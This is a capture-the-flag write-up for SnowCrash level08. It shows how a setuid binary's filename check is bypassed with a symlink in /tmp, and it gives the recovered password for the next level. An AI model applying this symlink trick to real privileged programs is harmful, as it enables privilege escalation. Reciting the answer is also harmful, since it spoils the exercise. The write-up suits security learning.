This time we have a binary file with the setuid making it execute with `flag08` privileges and a file `token` belonging to `flag08` that we do not have access to.

Executing the binary ask us for a file to open. Trying to pass token as argument do not work as we do not have the access to it.

```bash
level08@SnowCrash:~$ cat token
cat: token: Permission denied
level08@SnowCrash:~$ ./level08
./level08 [file to read]
level08@SnowCrash:~$ ./level08 token
You may not access 'token'
```

However, trying to pass a symlink to that very same file that we have access to works.

```bash
ln -s /home/user/level08/token /tmp/link ; ./level08 /tmp/link
```

It does not gives us the flag, but the password for `flag08` allowing us to use `getflag`: `quif5eloekouj29ke0vouxean`.
